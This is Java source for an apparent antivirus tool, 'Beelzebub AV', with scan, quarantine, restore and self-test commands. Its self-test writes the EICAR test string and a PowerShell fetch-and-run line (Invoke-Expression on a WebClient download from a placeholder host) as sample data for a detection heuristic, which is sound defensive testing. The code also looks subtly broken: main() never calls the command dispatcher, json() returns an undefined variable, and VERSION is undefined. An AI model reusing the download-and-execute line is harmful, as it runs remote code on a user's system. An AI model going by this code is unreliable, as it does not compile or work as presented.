package ai.duckos.beelzebub;

import java.io.IOException;

import java.nio.file.*;
import java.security.MessageDigest;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;
import java.util.*;
import java.util.concurrent.atomic.AtomicBoolean;

public final class Main {
    private Main() {}
    public static void main(String[] args) throws Exception {
        if (args.length > 0 && args[0].equals("--self-test")) { selfTest(); return; }
        if (args.length > 1 && args[0].equals("--scan")) {
            ScanResult result = new ScannerEngine(new SignatureCatalog()).scan(Path.of(args[1]), new AtomicBoolean(), null);
            System.out.println(json(result));
            if (result.threatsFound() > 0) System.exit(1);
            if (!result.coverageComplete()) System.exit(2);
            return;
        }
    }

    private static int run(String[] args) throws Exception {
        if (args.length == 0) {
            BeelzebubAV.open();
            return 0;
        }
        if (args[0].equals("advanced")) {
            int status = dev.ivanvhs.beelzebub.BavAdvanced.run(Arrays.copyOfRange(args, 1, args.length));
            return status;
        }
        return switch (args[0]) {
            case "--help", "-h", "help" -> { requireCount(args, 1); printHelp(); yield 0; }
            case "--version", "version" -> {
                requireCount(args, 1);
                System.out.println("Beelzebub AV " + VERSION + " (Duck OS / Java 21)");
                yield 0;
            }
            case "--self-test" -> { requireCount(args, 1); selfTest(); yield 0; }
            case "--scan" -> scanCommand(args);
            case "--import-signatures" -> importCommand(args);
            case "--quarantine" -> quarantineCommand(args);
            case "--quarantine-list" -> listQuarantineCommand(args);
            case "--restore" -> restoreCommand(args);
            default -> throw new IllegalArgumentException("unknown command '" + args[0] + "'; run --help");
        };
    }

    private static void requireCount(String[] args, int count) {
        if (args.length != count) throw new IllegalArgumentException("invalid argument count; run --help");
    }

    private static String safeMessage(Exception failure) {
        String message = failure.getMessage();
        return message == null || message.isBlank() ? failure.getClass().getSimpleName() : message;
    }

    private static void printHelp() {
        System.out.println("""
                BAV — Duck OS endpoint security workbench

                Usage:
                  java -jar beelzebub-av.jar                 Open the desktop UI
                  java -jar beelzebub-av.jar --version       Print product version
                  java -jar beelzebub-av.jar --scan DIR      Scan a directory (JSON report)
                  java -jar beelzebub-av.jar --import-signatures FILE
                                                            Import an unsigned local feed
                  java -jar beelzebub-av.jar --quarantine FILE
                                                            Encrypt and quarantine one file
                  java -jar beelzebub-av.jar --quarantine-list
                                                            List encrypted quarantine entries
                  java -jar beelzebub-av.jar --restore UUID  Restore one entry without overwrite
                  java -jar beelzebub-av.jar advanced ...    Run the advanced multi-engine CLI
                  java -jar beelzebub-av.jar --self-test     Run the endpoint self-test
                  java -jar beelzebub-av.jar --help          Show this help

                Feed formats:
                  SHA256|HIGH|label
                  SHA256|CRITICAL|label
                  hex:HEX_BYTES|HIGH|label
                  hex:HEX_BYTES|CRITICAL|label

                Exact byte patterns are 2–128 bytes. Imported local feeds are unsigned.
                Scan exit status: 0=no findings in completed limited scan, 1=findings, 2=incomplete/error.
                """);
    }

    private static int scanCommand(String[] args) throws IOException {
        requireCount(args, 2);
        ScanResult result = new ScannerEngine(new SignatureCatalog())
                .scan(Path.of(args[1]), new AtomicBoolean(), null);
        System.out.println(json(result));
        if (!result.coverageComplete()) return 2;
        return result.threatsFound() > 0 ? 1 : 0;
    }

    private static int importCommand(String[] args) throws IOException {
        requireCount(args, 2);
        SignatureCatalog catalog = new SignatureCatalog();
        int imported = catalog.importFile(Path.of(args[1]));
        System.out.println("{\"schema\":\"bav.signature-import.v1\",\"imported\":" + imported
                + ",\"active_indicators\":" + catalog.size()
                + ",\"feed_integrity\":\"unsigned-local-import\"}");
        return 0;
    }

    private static int quarantineCommand(String[] args) throws IOException {
        requireCount(args, 2);
        QuarantineService.Entry entry = new QuarantineService().quarantine(Path.of(args[1]));
        System.out.println("{\"schema\":\"bav.quarantine-entry.v1\",\"id\":\""
                + escape(entry.id()) + "\",\"name\":\"" + escape(entry.name())
                + "\",\"sha256\":\"" + escape(entry.sha256())
                + "\",\"size\":" + entry.size() + ",\"encrypted\":true}");
        return 0;
    }

    private static int listQuarantineCommand(String[] args) throws IOException {
        requireCount(args, 1);
        List<QuarantineService.Entry> entries = new QuarantineService().list();
        StringBuilder output = new StringBuilder("{\"schema\":\"bav.quarantine-list.v1\",\"entries\":[");
        for (int index = 0; index < entries.size(); index++) {
            QuarantineService.Entry entry = entries.get(index);
            if (index > 0) output.append(',');
            output.append("{\"id\":\"").append(escape(entry.id()))
                    .append("\",\"name\":\"").append(escape(entry.name()))
                    .append("\",\"sha256\":\"").append(escape(entry.sha256()))
                    .append("\",\"size\":").append(entry.size()).append('}');
        }
        System.out.println(output.append("]}"));
        return 0;
    }

    private static int restoreCommand(String[] args) throws IOException {
        requireCount(args, 2);
        Path restored = new QuarantineService().restore(args[1]);
        System.out.println("{\"schema\":\"bav.quarantine-restore.v1\",\"restored\":true,\"path\":\""
                + escape(restored.toString()) + "\"}");
        return 0;
    }

    private static String escape(String value) {
        StringBuilder out = new StringBuilder(value.length() + 16);
        for (int index = 0; index < value.length(); index++) {
            char ch = value.charAt(index);
            switch (ch) {
                case '\\' -> out.append("\\\\");
                case '"' -> out.append("\\\"");
                case '\b' -> out.append("\\b");
                case '\f' -> out.append("\\f");
                case '\n' -> out.append("\\n");
                case '\r' -> out.append("\\r");
                case '\t' -> out.append("\\t");
                default -> {
                    if (ch < 0x20) out.append(String.format(Locale.ROOT, "\\u%04x", (int) ch));
                    else out.append(ch);
                }
            }
        }
        return out.toString();
    }
    private static boolean coverageComplete(ScanResult result) {
        return !result.cancelled() && result.skipped() == 0 && result.failures() == 0;
    }

    private static QuietDefensePolicy.Decision policyDecision(ScanResult result) {
        boolean complete = coverageComplete(result);
        if (result.findings().isEmpty()) {
            return QuietDefensePolicy.evaluate(new QuietDefensePolicy.Context(
                    QuietDefensePolicy.Verdict.NO_FINDING, QuietDefensePolicy.Evidence.NONE,
                    complete, true, true, false, false, false));
        }

        boolean onlyEicar = result.findings().stream()
                .allMatch(finding -> "EICAR test file".equals(finding.name()));
        if (onlyEicar) {
            return QuietDefensePolicy.evaluate(new QuietDefensePolicy.Context(
                    QuietDefensePolicy.Verdict.TEST_SIGNAL, QuietDefensePolicy.Evidence.EICAR_TEST,
                    complete, true, true, false, false, false));
        }

        boolean heuristic = result.findings().stream().anyMatch(finding ->
                "Suspicious script pattern".equals(finding.name()) ||
                        "SUSPICIOUS".equalsIgnoreCase(finding.severity()));
        QuietDefensePolicy.Evidence evidence = heuristic
                ? QuietDefensePolicy.Evidence.HEURISTIC
                : QuietDefensePolicy.Evidence.UNSIGNED_LOCAL_INDICATOR;
        return QuietDefensePolicy.evaluate(new QuietDefensePolicy.Context(
                QuietDefensePolicy.Verdict.SUSPICIOUS, evidence,
                complete, true, true, false, false, false));
    }

    private static String json(ScanResult r) {
        QuietDefensePolicy.Decision policy = policyDecision(r);
        StringBuilder out = new StringBuilder("{\"schema\":\"beelzebub.scan-report.v1\",\"target\":\"")
                .append(escape(r.target().toString())).append("\",\"files_scanned\":").append(r.filesScanned())
                .append(",\"bytes_scanned\":").append(r.bytesScanned()).append(",\"skipped\":").append(r.skipped())
                .append(",\"failures\":").append(r.failures()).append(",\"cancelled\":").append(r.cancelled())
                .append(",\"timed_out\":").append(r.timedOut())
                .append(",\"budget_exceeded\":").append(r.budgetExceeded())
                .append(",\"coverage_complete\":").append(r.coverageComplete())
                .append(",\"duration_ms\":").append(r.duration().toMillis()).append(",\"findings\":[");
        for (int i=0;i<r.findings().size();i++) {
            var f=r.findings().get(i); if(i>0) out.append(',');
            out.append("{\"path\":\"").append(escape(f.path().toString())).append("\",\"sha256\":\"").append(f.sha256())
                    .append("\",\"name\":\"").append(escape(f.name())).append("\",\"severity\":\"").append(f.severity())
                    .append("\",\"reason\":\"").append(escape(f.reason())).append("\",\"size\":").append(f.size()).append('}');
        }
        return output.append("]}").toString();
    }

    private static void selfTest() throws Exception {
        Path temp = Files.createTempDirectory("beelzebub-self-test-");
        String previousData = System.getProperty("duckos.beelzebub.data");
        System.setProperty("duckos.beelzebub.data", temp.resolve("data").toString());
        try {
            String eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
            Path test = temp.resolve("eicar.com"); Files.writeString(test, "x".repeat(65536) + eicar);
            ScannerEngine engine = new ScannerEngine(new SignatureCatalog());
            var finding = engine.scanFile(test);
            if (finding == null || !finding.name().equals("EICAR test file")) throw new AssertionError("EICAR detector failed");

            Path archive = temp.resolve("eicar.zip");
            try (ZipOutputStream zip = new ZipOutputStream(Files.newOutputStream(archive))) {
                zip.putNextEntry(new ZipEntry("payload/eicar.com"));
                zip.write("x".repeat(65536).getBytes(java.nio.charset.StandardCharsets.US_ASCII));
                zip.write(eicar.getBytes(java.nio.charset.StandardCharsets.US_ASCII));
                zip.closeEntry();
            }
            var archiveFinding = engine.scanFile(archive);
            if (archiveFinding == null || !archiveFinding.reason().contains("payload/eicar.com"))
                throw new AssertionError("ZIP entry inspection failed");

            Path unsupported = temp.resolve("payload.rar");
            Files.write(unsupported, new byte[] {'R', 'a', 'r', '!', 0x1a, 7, 0});
            boolean unsupportedIsIncomplete = false;
            try {
                engine.scanFile(unsupported);
            } catch (java.io.IOException expected) {
                unsupportedIsIncomplete = expected.getMessage().contains("не поддерживается");
            }
            if (!unsupportedIsIncomplete)
                throw new AssertionError("Unsupported archive was not marked incomplete");

            Path archiveRoot = Files.createDirectory(temp.resolve("archive-root"));
            Files.copy(archive, archiveRoot.resolve("eicar.zip"));
            Path nested = archiveRoot.resolve("nested.zip");
            try (ZipOutputStream zip = new ZipOutputStream(Files.newOutputStream(nested))) {
                zip.putNextEntry(new ZipEntry("inner.zip"));
                zip.write(new byte[] {'P', 'K', 3, 4, 0, 0, 0, 0});
                zip.closeEntry();
            }
            ScanResult archiveScan = engine.scan(archiveRoot, new AtomicBoolean(false), null);
            if (archiveScan.findings().stream().noneMatch(item -> item.name().equals("EICAR test file")))
                throw new AssertionError("Directory ZIP scanning lost an inner finding");
            if (archiveScan.coverageComplete() || archiveScan.skipped() == 0)
                throw new AssertionError("Nested archive was incorrectly reported as fully scanned");

            Path script = temp.resolve("dropper.ps1");
            Files.writeString(script, "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://invalid.local/x'); [Convert]::FromBase64String('AA==')");
            var heuristic = engine.scanFile(script);
            if (heuristic == null || !heuristic.severity().equals("SUSPICIOUS")) throw new AssertionError("Script heuristic failed");
            Path known = temp.resolve("known.bin"); Files.writeString(known, "known-indicator-payload");
            String hash = HexFormat.of().formatHex(MessageDigest.getInstance("SHA-256").digest(Files.readAllBytes(known)));
            Path feed = temp.resolve("feed.txt"); Files.writeString(feed, hash + "|HIGH|Self-test indicator\n");
            SignatureCatalog imported = new SignatureCatalog(); imported.importFile(feed);
            if (!new ScannerEngine(imported).scanFile(known).name().equals("Self-test indicator")) throw new AssertionError("Signature import failed");
            try {
                Path link = temp.resolve("link");
                Files.createSymbolicLink(link, test);
                boolean rejected = false;
                try {
                    engine.scanFile(link);
                } catch (IOException expected) {
                    rejected = true;
                }
                if (!rejected) throw new AssertionError("Symlink was not rejected");
            } catch (UnsupportedOperationException | FileSystemException unavailable) {
                // The host filesystem may not permit creating symlinks for an unprivileged test.
            }
            Path original = temp.resolve("restore-me.txt"); Files.writeString(original, "quarantine-test");
            QuarantineService service = new QuarantineService(); var entry = service.quarantine(original);
            if (Files.exists(original)) throw new AssertionError("Quarantine did not move file");
            if (!Files.readString(service.restore(entry.id())).equals("quarantine-test")) throw new AssertionError("Restore failed");
            Path collision = temp.resolve("collision.txt"); Files.writeString(collision, "original");
            var collisionEntry = service.quarantine(collision); Files.writeString(collision, "do-not-overwrite");
            try { service.restore(collisionEntry.id()); throw new AssertionError("Restore overwrote existing file"); }
            catch (java.io.IOException expected) {}

            Path tamper = temp.resolve("tamper.txt"); Files.writeString(tamper, "original-payload");
            var tamperEntry = service.quarantine(tamper);
            Path storedTamper = AppPaths.quarantine().resolve(tamperEntry.id() + ".blob");
            Files.writeString(storedTamper, "modified-payload", StandardOpenOption.WRITE, StandardOpenOption.TRUNCATE_EXISTING);
            try { service.restore(tamperEntry.id()); throw new AssertionError("Restore accepted a modified quarantine object"); }
            catch (java.io.IOException expected) {}
            if (Files.exists(tamper)) throw new AssertionError("Tampered quarantine object was restored");

            System.out.println("Beelzebub AV self-test: PASS (EICAR buffer/ZIP, SHA-256, script heuristics, archive limits, symlink policy, quarantine integrity and restore collision)");
        } finally {
            if (previousData == null) System.clearProperty("duckos.beelzebub.data");
            else System.setProperty("duckos.beelzebub.data", previousData);
            try (var paths = Files.walk(temp)) {
                paths.sorted(Comparator.reverseOrder()).forEach(p -> { try { Files.deleteIfExists(p); } catch (Exception ignored) {} });
            }
        }
    }
}
